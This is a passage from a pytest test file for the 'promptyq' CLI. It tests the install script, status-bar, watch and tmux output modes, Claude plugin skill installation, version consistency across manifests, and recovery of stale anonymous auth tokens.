            text=True,
            check=False,
        )
        assert proc.returncode == 0, f"install.sh failed ({case_name}):\n{proc.stdout}\n{proc.stderr}"
        recorded_args = args_log.read_text(encoding="utf-8").splitlines() if args_log.is_file() else []
        return proc.stdout, recorded_args

    # 1) Custom remote HTTPS server_url in existing config.json is preserved
    out_custom, args_custom = _run_install("custom", "https://custom.example.com", [])
    assert "Server     : https://custom.example.com" in out_custom
    assert args_custom == ["init"]

    # 2) Stale loopback http://127.0.0.1:8765 is ignored -> falls back to default hosted URL
    out_stale, args_stale = _run_install("stale_loopback", "http://127.0.0.1:8765", [])
    assert f"Server     : {cli.DEFAULT_HOSTED_SERVER_URL}" in out_stale
    assert args_stale == ["init", "--server", cli.DEFAULT_HOSTED_SERVER_URL]

    # 3) Explicit --local overrides and targets http://127.0.0.1:8765
    out_local, args_local = _run_install("explicit_local", "https://custom.example.com", ["--local"])
    assert "Server     : http://127.0.0.1:8765" in out_local
    assert args_local == ["init", "--server", "http://127.0.0.1:8765"]

    # 4) pyproject.toml uses SPDX `license = "MIT"` with no deprecated license classifier & 0 setuptools warnings
    pyproject_text = (repo_root / "pyproject.toml").read_text(encoding="utf-8")
    assert 'license = "MIT"' in pyproject_text
    assert 'license = {text = "MIT"}' not in pyproject_text
    assert "License :: OSI Approved :: MIT License" not in pyproject_text
    assert f'version = "{__version__}"' in pyproject_text

    meta_dir = tmp_path / "wheel_meta"
    meta_dir.mkdir()
    monkeypatch.chdir(repo_root)
    with warnings.catch_warnings(record=True) as caught:
        warnings.simplefilter("always")
        dist_info = build_meta.prepare_metadata_for_build_wheel(str(meta_dir))
    assert dist_info.startswith(f"promptyq_client-{__version__}")
    license_warnings = [str(w.message) for w in caught if "pkg_resources" not in str(w.message).lower()]
    assert license_warnings == [], f"Unexpected setuptools metadata warnings: {license_warnings}"


def test_tail_once_remote_flush_defaults() -> None:
    import inspect
    from promptyq_client import pq_tailer

    params = inspect.signature(pq_tailer.tail_once).parameters
    assert params["timeout"].default >= 8.0
    assert params["max_flush_batches"].default is None
    assert params["max_flush_seconds"].default >= 30.0


# --------------------------------------------------------------------------------------
# 8. PonyTail Bar (`pq bar` / `pq statusline`), `pq watch`, `pq tmux`, Plugin & Docs
# --------------------------------------------------------------------------------------

class _Cp1252Stdout(io.StringIO):
    encoding = "cp1252"

    def isatty(self) -> bool:
        return False


def _sample_mini_payload(
    pid: str,
    name: str = "ponytail-repo",
    *,
    status: str = "clean",
    polluted: bool = False,
    turns: float = 1.5,
) -> Dict[str, Any]:
    return {
        "project": {"id": pid, "name": name, "agent": "claude-code", "branch": "main"},
        "coach_view": {
            "overall_score": 84,
            "overall_delta": 4,
            "efficiency_score": 78,
            "kv_cache_hit_pct": 91,
            "waste_pct": 12,
            "tokens_saved": 4200,
            "categories": [
                {"key": "prompt_clarity", "label": "Prompt Clarity", "score": 88},
                {"key": "plan_scope", "label": "Plan & Scope", "score": 82},
                {"key": "testing_debug", "label": "Testing & Debug", "score": 90},
                {"key": "security_quality", "label": "Security & Quality", "score": 85},
                {"key": "token_context", "label": "Token & Context", "score": 74},
            ],
            "thread_health": {
                "status": status,
                "context_polluted": polluted,
                "alert": "Repeated error loop detected across 4 turns",
                "avg_turns_to_green": turns,
            },
            "next_focus": {"text": "Add edge-case tests before refactoring"},
        },
        "mastery": {"assisted_pct": 85, "indep_pct": 72, "survival_14d_pct": 94},
        "active_domains": [
            {"pack_id": "auth", "name": "Auth", "gap_count": 2},
            {"pack_id": "sql", "name": "SQL", "gap_count": 0},
        ],
    }


def test_pq_bar_and_statusline_modes_ansi_plain_and_no_color(
    isolated_env: Path,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    repo = tmp_path / "ponytail-repo"
    repo.mkdir()
    entry = enable_project(repo, home_dir=isolated_env)
    pid = entry["id"]

    # Prevent background refresh subprocesses during statusline tests
    monkeypatch.setenv("PROMPTYQ_SCORE_REFRESH_ACTIVE", "1")
    monkeypatch.setattr(cli, "_use_ascii_symbols", lambda: False)
    cli._save_score_cache(pid, _sample_mini_payload(pid, name="ponytail-repo"), home_dir=isolated_env)

    # 1) Default `pq bar` reports `compact`
    assert cli.main(["bar", "--project-dir", str(repo), "--home-dir", str(isolated_env), "--json"]) == 0
    bar_default = json.loads(capsys.readouterr().out)
    assert bar_default["action"] == "show"
    assert bar_default["mode"] == "compact"
    assert "Craft 84" in bar_default["preview"]

    # 2) Cycle `pq bar off`, `lite`, `full`, `compact` with --json and 0600 config persistence
    prev = "compact"
    for target_mode in ("off", "lite", "full", "compact"):
        assert cli.main(["bar", target_mode, "--project-dir", str(repo), "--home-dir", str(isolated_env), "--json"]) == 0
        bar_out = json.loads(capsys.readouterr().out)
        assert bar_out["action"] == "set"
        assert bar_out["mode"] == target_mode
        assert bar_out["previous_mode"] == prev
        cfg_file = Path(bar_out["config_path"])
        assert cfg_file.is_file()
        assert stat.S_IMODE(cfg_file.stat().st_mode) == 0o600
        assert json.loads(cfg_file.read_text(encoding="utf-8"))["statusline_mode"] == target_mode
        prev = target_mode

    # 3) `pq statusline` honors saved `statusline_mode`: off -> empty output, exit 0
    assert cli.main(["bar", "off", "--home-dir", str(isolated_env), "--json"]) == 0
    capsys.readouterr()
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env)]) == 0
    assert capsys.readouterr().out == ""

    # 4) `lite` mode: clean (`PQ 84 · Eff 78 · ✓`) and polluted (`⚠ /compact`)
    assert cli.main(["bar", "lite", "--home-dir", str(isolated_env), "--json"]) == 0
    capsys.readouterr()
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env), "--plain"]) == 0
    lite_clean = capsys.readouterr().out.strip()
    assert lite_clean == "PQ 84 · Eff 78 · ✓", lite_clean

    cli._save_score_cache(
        pid,
        _sample_mini_payload(pid, name="ponytail-repo", status="polluted", polluted=True),
        home_dir=isolated_env,
    )
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env), "--plain"]) == 0
    lite_polluted = capsys.readouterr().out.strip()
    assert lite_polluted == "PQ 84 · Eff 78 · ⚠ /compact", lite_polluted

    # Restore clean payload for compact/full checks
    cli._save_score_cache(pid, _sample_mini_payload(pid, name="ponytail-repo"), home_dir=isolated_env)

    # 5) `compact` mode: 1-line summary
    assert cli.main(["bar", "compact", "--home-dir", str(isolated_env), "--json"]) == 0
    capsys.readouterr()
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env), "--plain"]) == 0
    compact_out = capsys.readouterr().out.strip()
    assert len(compact_out.splitlines()) == 1
    for tok in ("PQ ponytail-repo", "Craft 84", "Eff 78", "Cache 91%", "✓ clean", "1.5t"):
        assert tok in compact_out, (tok, compact_out)

    # 6) `full` (saved mode) and `--detail` override: 2-line PonyTail detail strip with Habits + Solo + Turns to Green
    assert cli.main(["bar", "full", "--home-dir", str(isolated_env), "--json"]) == 0
    capsys.readouterr()
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env), "--plain"]) == 0
    full_lines = capsys.readouterr().out.strip().splitlines()
    assert len(full_lines) == 2
    assert "Craft 84/100" in full_lines[0] and "Eff 78/100 (Cache 91%)" in full_lines[0]
    for tok in ("Habits", "Clarity 88", "Plan 82", "Test 90", "Sec 85", "Context 74", "Solo 72%", "1.5t green"):
        assert tok in full_lines[1], (tok, full_lines[1])

    assert cli.main(["bar", "compact", "--home-dir", str(isolated_env), "--json"]) == 0
    capsys.readouterr()
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env), "--detail", "--plain"]) == 0
    detail_lines = capsys.readouterr().out.strip().splitlines()
    assert detail_lines == full_lines

    # 7) `--ansi` emits ANSI escapes; `--plain` and `NO_COLOR=1` strip ANSI escapes
    monkeypatch.delenv("NO_COLOR", raising=False)
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env), "--ansi"]) == 0
    ansi_out = capsys.readouterr().out
    assert "\x1b[" in ansi_out

    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env), "--ansi", "--plain"]) == 0
    plain_out = capsys.readouterr().out
    assert "\x1b[" not in plain_out

    monkeypatch.setenv("NO_COLOR", "1")
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env), "--ansi"]) == 0
    no_color_out = capsys.readouterr().out
    assert "\x1b[" not in no_color_out

    # 8) cp1252 stdout falls back cleanly to ASCII without UnicodeEncodeError
    monkeypatch.undo()
    monkeypatch.setenv("HOME", str(isolated_env))
    monkeypatch.setenv("PROMPTYQ_HOME", str(isolated_env / ".promptyq"))
    monkeypatch.setenv("NO_COLOR", "1")
    monkeypatch.setenv("PROMPTYQ_SCORE_REFRESH_ACTIVE", "1")
    cp_buf = _Cp1252Stdout()
    monkeypatch.setattr(sys, "stdout", cp_buf)
    assert cli.main(["statusline", "--project-dir", str(repo), "--home-dir", str(isolated_env), "--mode", "full", "--plain"]) == 0
    ascii_out = cp_buf.getvalue()
    assert ascii_out.strip()
    assert ascii_out.isascii(), ascii_out
    ascii_out.encode("cp1252")
    assert "ok clean" in ascii_out
    assert "Habits" in ascii_out and "Solo 72%" in ascii_out


def test_pq_watch_once_modes_online_and_offline_cache_fallback(
    isolated_env: Path,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    repo = tmp_path / "watch-repo"
    repo.mkdir()
    entry = enable_project(repo, home_dir=isolated_env)
    pid = entry["id"]

    polluted_payload = _sample_mini_payload(
        pid,
        name="watch-repo",
        status="polluted",
        polluted=True,
        turns=2.4,
    )

    monkeypatch.setattr(cli, "_use_ascii_symbols", lambda: False)
    monkeypatch.setattr(
        cli,
        "_http_get_json",
        lambda url, timeout=3.0, token=None: (200, polluted_payload, None),
    )

    hotkeys = ("[1] lite", "[2] compact", "[3] full", "[r] refresh", "[c] copy /compact", "[q] quit")

    # 1) Online `pq watch --once --mode lite|compact|full --plain`
    for mode in ("lite", "compact", "full"):
        rc = cli.main(
            [
                "watch",
                "--once",
                "--mode",
                mode,
                "--plain",
                "--project-dir",
                str(repo),
                "--home-dir",
                str(isolated_env),
                "--server",
                "https://promptyq.example.com",
            ]
        )
        assert rc == 0
        out = capsys.readouterr().out
        assert "\x1b[" not in out
        assert "CONTEXT POLLUTED" in out
        assert "Repeated error loop detected" in out
        assert "● live" in out
        for key_label in hotkeys:
            assert key_label in out, (mode, key_label, out)

        if mode == "lite":
            assert "Craft 84/100 (+4)" in out
            assert "Eff 78/100" in out
            assert "Solo 72%" in out
        elif mode == "compact":
            assert "Clarity 88" in out and "Context 74" in out
            assert "Assisted 85%" in out and "Solo 72%" in out and "14d Surv 94%" in out and "2.4t green" in out
            assert "Auth (2g)" in out and "SQL" in out
        else:
            assert "5 Core Habits" in out
            for habit in ("Prompt Clarity", "Plan & Scope", "Testing & Debug", "Security & Quality", "Token & Context"):
                assert habit in out, (habit, out)
            assert "Project Mastery" in out
            assert "AI-Assisted 85%" in out
            assert "Verified Solo 72%" in out
            assert "14d Survival 94%" in out
            assert "Turns to Green 2.4t" in out
            assert "Active Domains:" in out and "Auth (2 gaps)" in out and "SQL" in out
            assert "Next Focus: Add edge-case tests before refactoring" in out

    # 2) Offline fallback renders cleanly from local score_cache when server is unreachable
    monkeypatch.setattr(
        cli,
        "_http_get_json",
        lambda url, timeout=3.0, token=None: (0, None, "connection refused"),
    )
    rc_off = cli.main(
        [
            "watch",
            "--once",
            "--mode",
            "compact",
            "--plain",
            "--project-dir",
            str(repo),
            "--home-dir",
            str(isolated_env),
            "--server",
            "https://promptyq.example.com",
        ]
    )
    assert rc_off == 0
    off_out = capsys.readouterr().out
    assert "\x1b[" not in off_out
    assert "● cached" in off_out
    assert "Offline fallback (connection refused)" in off_out
    assert "Craft 84/100" in off_out
    assert "Eff 78/100" in off_out
    assert "CONTEXT POLLUTED" in off_out

    # 3) cp1252 stdout ASCII safety for `pq watch --once`
    monkeypatch.undo()
    monkeypatch.setenv("HOME", str(isolated_env))
    monkeypatch.setenv("PROMPTYQ_HOME", str(isolated_env / ".promptyq"))
    monkeypatch.setenv("NO_COLOR", "1")
    monkeypatch.setattr(
        cli,
        "_http_get_json",
        lambda url, timeout=3.0, token=None: (200, polluted_payload, None),
    )
    cp_buf = _Cp1252Stdout()
    monkeypatch.setattr(sys, "stdout", cp_buf)
    rc_cp = cli.main(
        [
            "watch",
            "--once",
            "--mode",
            "full",
            "--plain",
            "--project-dir",
            str(repo),
            "--home-dir",
            str(isolated_env),
            "--server",
            "https://promptyq.example.com",
        ]
    )
    assert rc_cp == 0
    cp_out = cp_buf.getvalue()
    assert cp_out.strip()
    assert cp_out.isascii(), cp_out
    cp_out.encode("cp1252")
    assert "CONTEXT POLLUTED" in cp_out
    assert "Prompt Clarity" in cp_out
    assert "+-" in cp_out


def test_pq_tmux_snippet_install_idempotent_and_uninstall(
    isolated_env: Path,
    tmp_path: Path,
    capsys: pytest.CaptureFixture[str],
) -> None:
    tmux_home = tmp_path / "tmux-home"
    tmux_home.mkdir()
    conf = tmux_home / ".tmux.conf"
    user_lines = "set -g mouse on\nbind r source-file ~/.tmux.conf\n"
    conf.write_text(user_lines, encoding="utf-8")

    # 1) Default `pq tmux` prints `#(pq statusline --plain)` snippet
    assert cli.main(["tmux", "--home-dir", str(tmux_home)]) == 0
    snippet_out = capsys.readouterr().out
    assert "#(pq statusline --plain)" in snippet_out
    assert "set -g status-right" in snippet_out

    # 2) `pq tmux --install` appends managed block while preserving existing user lines
    assert cli.main(["tmux", "--install", "--home-dir", str(tmux_home), "--json"]) == 0
    inst1 = json.loads(capsys.readouterr().out)
    assert inst1["action"] == "install"
    assert inst1["status"] == "installed"
    after_inst1 = conf.read_text(encoding="utf-8")
    assert "set -g mouse on" in after_inst1
    assert "bind r source-file ~/.tmux.conf" in after_inst1
    assert "# >>> promptyq-tmux >>>" in after_inst1
    assert "#(pq statusline --plain)" in after_inst1
    assert "# <<< promptyq-tmux <<<" in after_inst1

    # 3) Second `pq tmux --install` is strictly idempotent
    assert cli.main(["tmux", "--install", "--home-dir", str(tmux_home), "--json"]) == 0
    inst2 = json.loads(capsys.readouterr().out)
    assert inst2["status"] == "unchanged"
    after_inst2 = conf.read_text(encoding="utf-8")
    assert after_inst2 == after_inst1
    assert after_inst2.count("# >>> promptyq-tmux >>>") == 1

    # 4) `pq tmux --uninstall` removes ONLY the managed block and keeps user lines intact
    assert cli.main(["tmux", "--uninstall", "--home-dir", str(tmux_home), "--json"]) == 0
    uninst1 = json.loads(capsys.readouterr().out)
    assert uninst1["action"] == "uninstall"
    assert uninst1["status"] == "removed"
    assert uninst1["removed"] is True
    after_uninst = conf.read_text(encoding="utf-8")
    assert "# >>> promptyq-tmux >>>" not in after_uninst
    assert "# <<< promptyq-tmux <<<" not in after_uninst
    assert "#(pq statusline --plain)" not in after_uninst
    assert "set -g mouse on" in after_uninst
    assert "bind r source-file ~/.tmux.conf" in after_uninst


def test_claude_plugin_manifests_skills_and_commands_lifecycle(tmp_path: Path) -> None:
    from promptyq_client.pq_hooks import install_agent_skills, uninstall_agent_skills

    repo_root = Path(__file__).resolve().parent.parent

    # 1) Validate .claude-plugin/plugin.json
    plugin_path = repo_root / ".claude-plugin" / "plugin.json"
    assert plugin_path.is_file()
    plugin = json.loads(plugin_path.read_text(encoding="utf-8"))
    assert plugin["name"] == "promptyq"
    assert plugin["version"] == __version__
    assert plugin["license"] == "MIT"
    assert plugin["author"]["email"] == "thakkardhruv033@gmail.com"
    assert plugin["skills"] == "./skills/"

    # 2) Validate .claude-plugin/marketplace.json
    marketplace_path = repo_root / ".claude-plugin" / "marketplace.json"
    assert marketplace_path.is_file()
    marketplace = json.loads(marketplace_path.read_text(encoding="utf-8"))
    assert marketplace["name"] == "promptyq"
    assert marketplace["owner"]["email"] == "thakkardhruv033@gmail.com"
    assert marketplace["metadata"]["version"] == __version__
    assert isinstance(marketplace["plugins"], list) and len(marketplace["plugins"]) >= 1
    entry = marketplace["plugins"][0]
    assert entry["name"] == "promptyq"
    assert entry["version"] == __version__
    assert entry["license"] == "MIT"
    assert entry["author"]["email"] == "thakkardhruv033@gmail.com"

    # 3) Validate skills/pq, skills/pq-bar, skills/pq-audit SKILL.md files exist and are non-empty
    for skill_name in ("pq", "pq-bar", "pq-audit"):
        skill_md = repo_root / "skills" / skill_name / "SKILL.md"
        assert skill_md.is_file(), f"Missing {skill_md}"
        content = skill_md.read_text(encoding="utf-8").strip()
        assert len(content) > 50, f"Skill file too short: {skill_md}"
        assert f"name: {skill_name}" in content

    # 4) install_agent_skills(["claude"]) installs /pq, /pq-bar, /pq-audit and preserves custom commands
    fake_home = tmp_path / "claude-home"
    commands_dir = fake_home / ".claude" / "commands"
    commands_dir.mkdir(parents=True)
    custom_file = commands_dir / "my-custom.md"
    custom_body = "# My Custom Slash Command\nDo not touch me.\n"
    custom_file.write_text(custom_body, encoding="utf-8")

    inst = install_agent_skills(["claude"], home_dir=fake_home)
    assert inst["claude"]["status"] == "installed"
    assert inst["claude_bar"]["status"] == "installed"
    assert inst["claude_audit"]["status"] == "installed"

    managed_files = [
        commands_dir / "pq.md",
        commands_dir / "pq-bar.md",
        commands_dir / "pq-audit.md",
    ]
    for mf in managed_files:
        assert mf.is_file(), f"Expected installed command file {mf}"
        assert "promptyq-managed-skill" in mf.read_text(encoding="utf-8")
    assert custom_file.is_file() and custom_file.read_text(encoding="utf-8") == custom_body

    # 5) uninstall_agent_skills(["claude"]) removes ONLY PromptyQ-managed files
    uninst = uninstall_agent_skills(["claude"], home_dir=fake_home)
    assert uninst["claude"]["removed"] is True
    assert uninst["claude_bar"]["removed"] is True
    assert uninst["claude_audit"]["removed"] is True
    for mf in managed_files:
        assert not mf.exists(), f"Expected managed file removed: {mf}"
    assert custom_file.is_file() and custom_file.read_text(encoding="utf-8") == custom_body


def test_public_docs_md_and_readme_links() -> None:
    repo_root = Path(__file__).resolve().parent.parent
    docs_md = repo_root / "DOCS.md"
    readme_md = repo_root / "README.md"
    assert docs_md.is_file()
    assert readme_md.is_file()

    docs_text = docs_md.read_text(encoding="utf-8")
    readme_text = readme_md.read_text(encoding="utf-8")
    combined = docs_text + "\n" + readme_text

    for shared_token in ("https://v3.92-5-14-65.sslip.io/docs", "pq bar", "pq watch", "pq tmux"):
        assert shared_token in docs_text, f"Missing {shared_token!r} in DOCS.md"
        assert shared_token in readme_text, f"Missing {shared_token!r} in README.md"

    assert "thakkardhruv033@gmail.com" in docs_text
    assert "DOCS.md" in readme_text
    assert ".claude-plugin" in readme_text
    for required in (
        "https://v3.92-5-14-65.sslip.io/docs",
        "thakkardhruv033@gmail.com",
        "pq bar",
        "pq watch",
        "pq tmux",
        ".claude-plugin",
    ):
        assert required in combined


def test_macos_mini_auto_remote_tail_sync_and_install_sh_flush(tmp_path: Path) -> None:
    import os
    import plistlib
    import subprocess

    repo_root = Path(__file__).resolve().parent.parent

    # 1) macos-mini/Sources/main.swift auto remote tail sync symbols & JS bridge
    main_swift = (repo_root / "macos-mini" / "Sources" / "main.swift").read_text(encoding="utf-8")
    for token in (
        "syncLocalTranscriptsIfRemote",
        "startRemoteTailSyncTimer",
        "isRemoteTailSyncRunning",
        '"syncLocalTail"',
        "remoteTailSyncTimer?.invalidate()",
        "window.PQMini.refresh()",
    ):
        assert token in main_swift, f"Missing expected symbol {token!r} in macos-mini/Sources/main.swift"

    # 2) install.sh checks projects.json and runs `tail --once --flush` non-fatally after `pq init`
    install_sh_path = repo_root / "install.sh"
    install_sh = install_sh_path.read_text(encoding="utf-8")
    init_idx = install_sh.find('pq" init')
    projects_idx = install_sh.find("projects.json", init_idx)
    tail_idx = install_sh.find("tail --once --flush", projects_idx)
    assert init_idx != -1, "Missing pq init invocation in install.sh"
    assert projects_idx != -1 and projects_idx > init_idx, "install.sh must check projects.json after pq init"
    assert tail_idx != -1 and tail_idx > projects_idx, "install.sh must run tail --once --flush after checking projects.json"
    tail_line = install_sh[tail_idx:].splitlines()[0]
    assert "|| true" in tail_line, f"Expected non-fatal `|| true` on tail flush line, got: {tail_line!r}"

    # Runtime verification of install.sh flush gating & non-fatal failure handling
    def _run_install_case(case_name: str, with_projects_json: bool, fail_tail: bool) -> List[str]:
        fake_home = tmp_path / f"flush_{case_name}"
        pq_home = fake_home / ".promptyq"
        venv_bin = pq_home / "venv" / "bin"
        venv_bin.mkdir(parents=True)

        (venv_bin / "python").symlink_to(sys.executable)
        pip_stub = venv_bin / "pip"
        pip_stub.write_text("#!/usr/bin/env bash\nexit 0\n", encoding="utf-8")
        pip_stub.chmod(0o755)

        calls_log = fake_home / "pq_calls.log"
        tail_rc = 1 if fail_tail else 0
        pq_stub = venv_bin / "pq"
        pq_stub.write_text(
            f'#!/usr/bin/env bash\n'
            f'printf "%s\\n" "$*" >> "{calls_log}"\n'
            f'if [[ "${{1:-}}" == "tail" ]]; then exit {tail_rc}; fi\n'
            f'exit 0\n',
            encoding="utf-8",
        )
        pq_stub.chmod(0o755)
        pq_run_stub = venv_bin / "pq-run"
        pq_run_stub.write_text("#!/usr/bin/env bash\nexit 0\n", encoding="utf-8")
        pq_run_stub.chmod(0o755)

        if with_projects_json:
            (pq_home / "projects.json").write_text(json.dumps({"projects": {}}), encoding="utf-8")

        env = dict(os.environ)
        env["HOME"] = str(fake_home)
        env.pop("PROMPTYQ_SERVER_URL", None)
        env.pop("PROMPTYQ_HOME", None)

        proc = subprocess.run(
            ["bash", str(install_sh_path), "--no-launch", "--no-app"],
            env=env,
            capture_output=True,
            text=True,
            check=False,
        )
        assert proc.returncode == 0, f"install.sh failed ({case_name}):\n{proc.stdout}\n{proc.stderr}"
        return calls_log.read_text(encoding="utf-8").splitlines() if calls_log.is_file() else []

    calls_with_projects = _run_install_case("with_projects_nonfatal", with_projects_json=True, fail_tail=True)
    assert len(calls_with_projects) == 2, calls_with_projects
    assert calls_with_projects[0].startswith("init "), calls_with_projects
    assert calls_with_projects[1] == "tail --once --flush --max-age-days 14", calls_with_projects

    calls_without_projects = _run_install_case("without_projects", with_projects_json=False, fail_tail=False)
    assert len(calls_without_projects) == 1, calls_without_projects
    assert calls_without_projects[0].startswith("init "), calls_without_projects

    # 3) Version 3.4.1 matches __version__ across all client manifests & macOS sources
    assert __version__ == "3.4.1"

    plist_data = plistlib.loads((repo_root / "macos-mini" / "Info.plist").read_bytes())
    assert plist_data["CFBundleShortVersionString"] == __version__

    assert f'defaultVersion = "{__version__}"' in main_swift
    assert f"PromptyQMini/{__version__}" in main_swift

    pyproject_text = (repo_root / "pyproject.toml").read_text(encoding="utf-8")
    assert f'version = "{__version__}"' in pyproject_text

    plugin_json = json.loads((repo_root / ".claude-plugin" / "plugin.json").read_text(encoding="utf-8"))
    assert plugin_json["version"] == __version__

    marketplace_json = json.loads((repo_root / ".claude-plugin" / "marketplace.json").read_text(encoding="utf-8"))
    assert marketplace_json["metadata"]["version"] == __version__
    assert marketplace_json["plugins"][0]["version"] == __version__


# --------------------------------------------------------------------------------------
# Stale-Token 401 Auto-Recovery Regression Tests (v3.3.5)
# --------------------------------------------------------------------------------------


def test_ensure_anonymous_auth_verifies_existing_recovers_401_and_preserves_offline(
    isolated_env: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from promptyq_client.pq_hooks import config_path, load_config, save_config

    server = "https://v3.92-5-14-65.sslip.io"
    monkeypatch.delenv("PROMPTYQ_TELEMETRY", raising=False)

    # 1) Existing valid token (GET /me -> 200): returns status="existing", 0 POST calls, preserves token
    post_calls: List[Dict[str, Any]] = []
    get_calls: List[Dict[str, Any]] = []

    def _mock_post(url: str, payload: Dict[str, Any], *, timeout: float = 5.0, token: str | None = None, extra_headers=None):
        post_calls.append({"url": url, "payload": dict(payload)})
        return 200, {"token": "pq_fresh_anon_tok_2", "user_id": "anon_fresh_2", "created": True}, None

    def _mock_get_200(url: str, *, timeout: float = 5.0, token: str | None = None, extra_headers=None):
        get_calls.append({"url": url, "token": token})
        return 200, {"id": "anon_valid_1"}, None

    monkeypatch.setattr(cli, "_http_post_json", _mock_post)
    monkeypatch.setattr(cli, "_http_get_json", _mock_get_200)

    cfg_valid: Dict[str, Any] = {
        "server_url": server,
        "device_id": "dev_valid_1111",
        "api_token": "pq_valid_existing_tok",
        "token": "pq_valid_existing_tok",
    }
    save_config(cfg_valid)

    res_valid = cli.ensure_anonymous_auth(server, cfg_valid, install_method="cli", save=True)
    assert res_valid["status"] == "existing"
    assert res_valid["authenticated"] is True
    assert len(post_calls) == 0
    assert len(get_calls) == 1 and get_calls[0]["url"] == f"{server}/me"
    assert get_calls[0]["token"] == "pq_valid_existing_tok"
    assert cfg_valid["api_token"] == "pq_valid_existing_tok"
    assert cfg_valid["token"] == "pq_valid_existing_tok"

    # 2) Existing stale token (GET /me -> 401): mints fresh anonymous token, replaces api_token & token (0600)
    monkeypatch.setattr(
        cli,
        "_http_get_json",
        lambda url, *, timeout=5.0, token=None, extra_headers=None: (401, {"detail": "invalid token"}, "HTTP 401"),
    )
    cfg_stale: Dict[str, Any] = {
        "server_url": server,
        "device_id": "dev_stale_2222",
        "api_token": "pq_stale_tok_old",
        "token": "pq_stale_tok_old",
        "user_id": "anon_old_1",
    }
    save_config(cfg_stale)

    res_stale = cli.ensure_anonymous_auth(server, cfg_stale, install_method="cli", save=True)
    assert res_stale["authenticated"] is True
    assert res_stale.get("refreshed") is True
    assert res_stale["status"] == "provisioned"
    assert len(post_calls) == 1
    assert post_calls[0]["url"] == f"{server}/api/v3/auth/anonymous"
    assert cfg_stale["api_token"] == "pq_fresh_anon_tok_2"
    assert cfg_stale["token"] == "pq_fresh_anon_tok_2"
    assert cfg_stale["user_id"] == "anon_fresh_2"

    saved_cfg = load_config()
    assert saved_cfg["api_token"] == "pq_fresh_anon_tok_2"
    assert saved_cfg["token"] == "pq_fresh_anon_tok_2"
    assert stat.S_IMODE(config_path().stat().st_mode) == 0o600

    # 3) Offline (GET /me -> 0): preserves existing token, returns status="existing_offline", 0 new POST calls
    monkeypatch.setattr(
        cli,
        "_http_get_json",
        lambda url, *, timeout=5.0, token=None, extra_headers=None: (0, None, "network unreachable"),
    )
    cfg_offline: Dict[str, Any] = {
        "server_url": server,
        "device_id": "dev_offline_3333",
        "api_token": "pq_keep_offline_tok",
        "token": "pq_keep_offline_tok",
    }
    save_config(cfg_offline)

    res_offline = cli.ensure_anonymous_auth(server, cfg_offline, install_method="cli", save=True)
    assert res_offline["status"] == "existing_offline"
    assert res_offline["authenticated"] is True
    assert len(post_calls) == 1  # No additional POST
    assert cfg_offline["api_token"] == "pq_keep_offline_tok"
    assert cfg_offline["token"] == "pq_keep_offline_tok"


def test_pq_init_clears_offsets_when_recovering_stale_401_token(
    isolated_env: Path,
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    import sqlite3
    from promptyq_client.pq_hooks import config_path, load_config, save_config
    from promptyq_client.pq_tailer import default_offsets_db_path

    server = "https://v3.92-5-14-65.sslip.io"
    save_config(
        {
            "server_url": server,
            "device_id": "dev_init_stale_99",
            "api_token": "pq_stale_init_tok",
            "token": "pq_stale_init_tok",
        }
    )

    odb_path = default_offsets_db_path(home_dir=isolated_env)
    odb = TailerOffsetDB(odb_path)
    odb.sync_server_url(server)

    dummy_log = tmp_path / "session.jsonl"
    dummy_log.write_text('{"type":"user"}\n', encoding="utf-8")
    odb.save_checkpoint(
        dummy_log,
        agent="claude",
        inode=12345,
        byte_offset=42,
        file_size=42,
        mtime_ns=1700000000000000000,
        state={"cwd": str(tmp_path), "project_id": "proj_abc"},
    )
    odb.update_message_usage(
        "claude",
        "sess_1",
        "msg_1",
        {"input_tokens": 120, "output_tokens": 45},
    )

    with sqlite3.connect(odb_path) as conn:
        assert conn.execute("SELECT COUNT(*) FROM file_offsets").fetchone()[0] == 1
        assert conn.execute("SELECT COUNT(*) FROM seen_message_usage").fetchone()[0] == 1
        assert conn.execute("SELECT value FROM meta WHERE key = 'server_url'").fetchone()[0] == server

    monkeypatch.setattr(
        cli,
        "_http_get_json",
        lambda url, *, timeout=5.0, token=None, extra_headers=None: (401, {"detail": "unauthorized"}, "HTTP 401"),
    )
    monkeypatch.setattr(
        cli,
        "_http_post_json",
        lambda url, payload, *, timeout=5.0, token=None, extra_headers=None: (
            200,
            {"token": "pq_fresh_init_tok", "user_id": "anon_init_fresh", "created": True},
            None,
        ),
    )

    rc = cli.main(
        [
            "init",
            "--server",
            server,
            "--home-dir",
            str(isolated_env),
            "--no-skills",
            "--no-statusline",
            "--json",
        ]
    )
    assert rc == 0
    out = json.loads(capsys.readouterr().out)
    assert out["anonymous_auth"]["authenticated"] is True
    assert out["anonymous_auth"]["refreshed"] is True

    cfg = load_config()
    assert cfg["api_token"] == "pq_fresh_init_tok"
    assert cfg["token"] == "pq_fresh_init_tok"
    assert stat.S_IMODE(config_path().stat().st_mode) == 0o600

    with sqlite3.connect(odb_path) as conn:
        assert conn.execute("SELECT COUNT(*) FROM file_offsets").fetchone()[0] == 0
        assert conn.execute("SELECT COUNT(*) FROM seen_message_usage").fetchone()[0] == 0
        assert conn.execute("SELECT value FROM meta WHERE key = 'server_url'").fetchone()[0] == server


def test_flush_spool_auto_recovers_from_http_401_once_and_respects_env_token(
    isolated_env: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    from urllib.error import HTTPError
    from promptyq_client import pq_hooks
    from promptyq_client.pq_hooks import config_path, load_config, save_config

    server = "https://v3.92-5-14-65.sslip.io"
    batch_url = f"{server}/events/batch"
